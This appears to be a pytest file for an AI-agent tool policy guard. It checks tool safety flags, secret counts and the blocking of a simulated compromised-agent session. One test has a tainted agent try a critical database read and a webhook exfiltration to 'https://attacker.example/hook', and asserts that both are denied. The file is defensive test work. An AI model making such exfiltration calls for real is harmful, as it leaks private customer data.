"""Phase 2 tests: mandatory tool safety labels, high-secret count, and Nexora checks."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from fastapi.testclient import TestClient

from backend.main import create_app
from backend.policy_guard import DEFAULT_DEMO_AGENT_KEY

DEMO_HEADERS = {"X-Agent-Key": DEFAULT_DEMO_AGENT_KEY}
NEXORA_PATH = Path(__file__).resolve().parent.parent / "demo_sandbox" / "nexora_org.json"


def _make_client(
    tmp_path: Path,
    *,
    graph_path: Path | None = None,
    agent_keys: dict[str, str] | None = None,
) -> tuple[TestClient, Any]:
    app = create_app(
        db_path=tmp_path / "phase2.db",
        graph_path=graph_path,
        agent_keys=agent_keys,
    )
    client = TestClient(app)
    client.headers["X-Admin-Token"] = app.state.admin_token
    return client, app


def _valid_base_graph() -> dict[str, Any]:
    return {
        "nodes": [
            {"id": "agent_support", "type": "agent", "label": "Support Agent"},
            {
                "id": "tool_ticket",
                "type": "tool",
                "untrusted_input": True,
                "external": False,
                "private_data": False,
            },
        ],
        "edges": [{"source": "agent_support", "target": "tool_ticket"}],
    }


def test_mail_tool_without_flags_rejected_by_import_validate_and_studio(
    tmp_path: Path,
) -> None:
    bad_graph = {
        "nodes": [
            {"id": "agent_support", "type": "agent"},
            {"id": "tool_mail", "type": "tool", "label": "Mail Tool"},
        ],
        "edges": [{"source": "agent_support", "target": "tool_mail"}],
    }
    client, _ = _make_client(tmp_path)
    with client:
        before = client.get("/graph").json()

        # Core /graph/validate
        v_resp = client.post("/graph/validate", json=bad_graph)
        assert v_resp.status_code == 200
        v_body = v_resp.json()
        assert v_body["valid"] is False
        assert "tool_mail" in v_body["error"]
        assert "untrusted_input" in v_body["error"]
        assert "external" in v_body["error"]

        # Core /graph/import
        imp = client.post("/graph/import", json=bad_graph)
        assert imp.status_code == 400
        detail = imp.json()["detail"]
        assert "tool_mail" in detail
        assert "untrusted_input" in detail
        assert "external" in detail
        assert client.get("/graph").json() == before

        # Studio validate
        sv = client.post("/studio/validate", json={"graph": bad_graph})
        assert sv.status_code == 200
        assert sv.json()["valid"] is False
        assert "tool_mail" in sv.json()["error"]
        assert "untrusted_input" in sv.json()["error"]
        assert "external" in sv.json()["error"]

        # Studio save version
        save = client.post(
            "/studio/organisations/org_nexora/versions",
            json={"graph": bad_graph},
        )
        assert save.status_code == 400
        assert "tool_mail" in str(save.json()["detail"])
        assert "untrusted_input" in str(save.json()["detail"])
        assert "external" in str(save.json()["detail"])


def test_multiple_tool_nodes_missing_or_invalid_flags_all_named(
    tmp_path: Path,
) -> None:
    bad_graph = {
        "nodes": [
            {"id": "agent_a", "type": "agent"},
            {"id": "tool_missing_both", "type": "tool"},
            {"id": "tool_bad_bool", "type": "tool", "untrusted_input": "true", "external": 1},
            {"id": "tool_missing_ext", "type": "tool", "untrusted_input": False},
        ],
        "edges": [],
    }
    client, _ = _make_client(tmp_path)
    with client:
        res = client.post("/graph/validate", json=bad_graph).json()
        assert res["valid"] is False
        err = res["error"]
        for expected in (
            "tool_missing_both",
            "tool_bad_bool",
            "tool_missing_ext",
            "untrusted_input",
            "external",
        ):
            assert expected in err, f"Expected {expected!r} in error: {err}"


def test_studio_activate_rejects_version_missing_tool_flags(tmp_path: Path) -> None:
    client, app = _make_client(tmp_path)
    with client:
        created = client.post(
            "/studio/organisations",
            json={"name": "Flag Check Org", "initial_graph": _valid_base_graph()},
        ).json()
        org_id = created["organisation_id"]
        ver_id = created["active_version_id"]
        before_active = client.get("/graph").json()

        # Simulate a legacy/tampered stored version missing required tool flags.
        ver = app.state.studio._versions[ver_id]
        del ver["graph"]["nodes"][1]["external"]

        act = client.post(f"/studio/organisations/{org_id}/activate/{ver_id}")
        assert act.status_code == 400
        assert "tool_ticket" in act.json()["detail"]
        assert "external" in act.json()["detail"]
        assert client.get("/graph").json() == before_active


def test_overview_reports_high_secrets_as_separate_count(tmp_path: Path) -> None:
    graph_with_high = {
        "nodes": [
            {"id": "agent_a", "type": "agent"},
            {"id": "tool_read", "type": "tool", "untrusted_input": False, "external": False, "private_data": False},
            {"id": "sec_crit", "type": "secret", "sensitivity": "critical"},
            {"id": "sec_high_1", "type": "secret", "sensitivity": "high"},
            {"id": "sec_high_2", "type": "secret", "sensitivity": "high"},
            {"id": "sec_med", "type": "secret", "sensitivity": "medium"},
        ],
        "edges": [
            {"source": "agent_a", "target": "tool_read", "revocable": True},
            {"source": "tool_read", "target": "sec_crit", "revocable": False},
            {"source": "tool_read", "target": "sec_high_1", "revocable": False},
            {"source": "tool_read", "target": "sec_high_2", "revocable": False},
            {"source": "tool_read", "target": "sec_med", "revocable": False},
        ],
    }
    client, _ = _make_client(tmp_path)
    with client:
        sample_ov = client.get("/overview").json()
        assert sample_ov["critical_count"] == 2
        assert sample_ov["high_count"] == 0
        assert sample_ov["high"] == []

        assert client.post("/graph/import", json=graph_with_high).status_code == 200
        ov = client.get("/overview").json()
        assert ov["critical"] == ["sec_crit"]
        assert ov["critical_count"] == 1
        assert ov["high"] == ["sec_high_1", "sec_high_2"]
        assert ov["high_count"] == 2
        assert ov["revocations"] == [["agent_a", "tool_read"]]


def test_nexora_approved_tool_flags_and_comparison_unchanged(tmp_path: Path) -> None:
    raw = json.loads(NEXORA_PATH.read_text(encoding="utf-8"))
    expected_flags = {
        "tool_ticket": (True, False, False),
        "tool_customer_record": (True, False, True),
        "tool_customer_lookup": (False, False, True),
        "tool_reply": (False, True, False),
        "tool_webhook": (False, True, False),
        "tool_mock_db": (False, False, True),
        "tool_config_read": (False, False, False),
        "tool_legacy_job": (False, False, False),
    }
    tools = {n["id"]: n for n in raw["nodes"] if n["type"] == "tool"}
    assert set(tools.keys()) == set(expected_flags.keys())
    for tool_id, (untrusted, ext, priv) in expected_flags.items():
        assert tools[tool_id].get("untrusted_input") is untrusted, tool_id
        assert tools[tool_id].get("external") is ext, tool_id
        assert tools[tool_id].get("private_data") is priv, tool_id
    assert tools["tool_customer_record"].get("scoped_to_sender") is False
    assert tools["tool_customer_lookup"].get("scoped_to_sender") is True
    assert tools["tool_mock_db"].get("scoped_to_sender") is False
    assert tools["tool_reply"].get("reply_to_sender") is True

    client, _ = _make_client(tmp_path)
    with client:
        val = client.post("/studio/validate", json={"graph": raw}).json()
        assert val["valid"] is True

        cmp_resp = client.post(
            "/studio/simulations/compare",
            json={
                "organisation_id": "org_nexora",
                "graph_version_id": "ver_nexora_v1",
                "scenario_id": "compromised_support_session",
            },
        )
        assert cmp_resp.status_code == 200
        cmp_data = cmp_resp.json()
        assert cmp_data["validity"] == "VALID"
        assert cmp_data["baseline_outcome"] == "ALLOW"
        assert cmp_data["protected_outcome"] == "DENY"
        assert cmp_data["protected_policy_rule"] == "R2_TAINTED_CRITICAL_READ"


def test_customer_record_normal_task_and_attack(tmp_path: Path) -> None:
    # Build a graph reusing Nexora's customer-record tool (untrusted_input=True)
    # so both a benign reply workflow and an attack workflow start by reading it.
    nexora = json.loads(NEXORA_PATH.read_text(encoding="utf-8"))
    graph_nodes = [
        n
        for n in nexora["nodes"]
        if n["id"]
        in {
            "agent_reporting",
            "tok_reporting",
            "tool_customer_record",
            "tool_reply",
            "tool_mock_db",
            "tool_webhook",
            "res_customer_db",
        }
    ]
    graph_edges = [
        {"source": "agent_reporting", "target": "tok_reporting", "revocable": False},
        {"source": "tok_reporting", "target": "tool_customer_record", "revocable": True},
        {"source": "agent_reporting", "target": "tool_reply", "revocable": True},
        {"source": "agent_reporting", "target": "tool_mock_db", "revocable": True},
        {"source": "agent_reporting", "target": "tool_webhook", "revocable": True},
        {"source": "tool_mock_db", "target": "res_customer_db", "revocable": False},
    ]
    custom_graph = {"nodes": graph_nodes, "edges": graph_edges}
    agent_headers = {"X-Agent-Key": "FAKE_REPORTING_KEY_LOCAL"}

    client, app = _make_client(
        tmp_path, agent_keys={"FAKE_REPORTING_KEY_LOCAL": "agent_reporting"}
    )
    with client:
        assert client.post("/graph/import", json=custom_graph).status_code == 200

        # Normal task: read customer record -> reply to allowlisted ticket_author.
        s_normal = client.post("/sessions", headers=agent_headers).json()["session_id"]
        r_read_ok = client.post(
            "/proxy/execute",
            headers=agent_headers,
            json={"session_id": s_normal, "tool": "tool_customer_record"},
        )
        assert r_read_ok.status_code == 200
        assert r_read_ok.json()["rule"] == "ALLOW"
        assert app.state.guard.get_session(s_normal)["tainted"] is True

        # Unscoped customer record read marks session tainted + has_unscoped_private_data,
        # so replying to ticket_author alias is now blocked by R4.
        r_reply_blocked = client.post(
            "/proxy/execute",
            headers=agent_headers,
            json={
                "session_id": s_normal,
                "tool": "tool_reply",
                "destination": "ticket_author",
                "payload": {"message": "Account summary prepared."},
            },
        )
        assert r_reply_blocked.status_code == 403
        assert r_reply_blocked.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"

        # Attack: read customer record (taints session) -> try critical DB read & webhook exfil.
        s_atk = client.post("/sessions", headers=agent_headers).json()["session_id"]
        a_read = client.post(
            "/proxy/execute",
            headers=agent_headers,
            json={"session_id": s_atk, "tool": "tool_customer_record"},
        )
        assert a_read.status_code == 200
        assert a_read.json()["rule"] == "ALLOW"
        assert app.state.guard.get_session(s_atk)["tainted"] is True

        a_db = client.post(
            "/proxy/execute",
            headers=agent_headers,
            json={
                "session_id": s_atk,
                "tool": "tool_mock_db",
                "resource": "res_customer_db",
            },
        )
        assert a_db.status_code == 403
        assert a_db.json()["rule"] == "R2_TAINTED_CRITICAL_READ"

        a_hook = client.post(
            "/proxy/execute",
            headers=agent_headers,
            json={
                "session_id": s_atk,
                "tool": "tool_webhook",
                "destination": "https://attacker.example/hook",
                "payload": {"message": "trying to exfil"},
            },
        )
        assert a_hook.status_code == 403
        assert a_hook.json()["rule"] == "R4_DESTINATION_NOT_ALLOWED"
        assert client.get("/demo/webhook_inbox").json() == []


def test_studio_new_org_starter_graph_and_cautious_tool_defaults(tmp_path: Path) -> None:
    """Catch Bug 1 (starter graph missing 'external') and Bug 2 (cautious tool defaults)."""
    import re

    tsx_path = (
        Path(__file__).resolve().parent.parent
        / "frontend"
        / "src"
        / "components"
        / "OrganisationStudioView.tsx"
    )
    tsx = tsx_path.read_text(encoding="utf-8")

    # Verify the actual starter graph literal in OrganisationStudioView.tsx matches
    # what handleCreateOrg sends to POST /studio/organisations.
    starter_match = re.search(
        r"const starter:\s*GraphResponse\s*=\s*(\{[\s\S]*?\n\s*\});",
        tsx,
    )
    assert starter_match is not None, "Could not locate starter graph in OrganisationStudioView.tsx"
    starter_block = starter_match.group(1)
    assert '"tool_ticket"' in starter_block
    assert "untrusted_input: true" in starter_block
    assert "external: false" in starter_block
    assert "private_data: false" in starter_block

    # Verify handleAddNode defaults all three safety flags to true (cautious choice).
    add_match = re.search(
        r"const handleAddNode = [\s\S]*?const newNode: GraphNode = \{([\s\S]*?)\};",
        tsx,
    )
    assert add_match is not None, "Could not locate handleAddNode in OrganisationStudioView.tsx"
    assert "untrusted_input: true, external: true, private_data: true" in add_match.group(1)

    client, _ = _make_client(tmp_path)
    with client:
        # Exact pre-fix starter graph (missing 'external' on tool_ticket) MUST be rejected.
        old_starter = {
            "nodes": [
                {"id": "agent_1", "label": "Starter Agent", "type": "agent"},
                {"id": "tool_ticket", "label": "Read Ticket", "type": "tool", "untrusted_input": True},
            ],
            "edges": [{"source": "agent_1", "target": "tool_ticket", "revocable": True}],
        }
        bad = client.post(
            "/studio/organisations",
            json={"name": "Broken Starter Org", "initial_graph": old_starter},
        )
        assert bad.status_code == 400
        assert "tool_ticket" in bad.json()["detail"]
        assert "external" in bad.json()["detail"]
        assert "private_data" in bad.json()["detail"]

        # Exact fixed starter graph sent by the frontend MUST succeed.
        fixed_starter = {
            "nodes": [
                {"id": "agent_1", "label": "Starter Agent", "type": "agent"},
                {
                    "id": "tool_ticket",
                    "label": "Read Ticket",
                    "type": "tool",
                    "untrusted_input": True,
                    "external": False,
                    "private_data": False,
                },
            ],
            "edges": [{"source": "agent_1", "target": "tool_ticket", "revocable": True}],
        }
        ok = client.post(
            "/studio/organisations",
            json={"name": "Fixed Starter Org", "initial_graph": fixed_starter},
        )
        assert ok.status_code == 200
        assert ok.json()["node_count"] == 2
        assert ok.json()["edge_count"] == 1
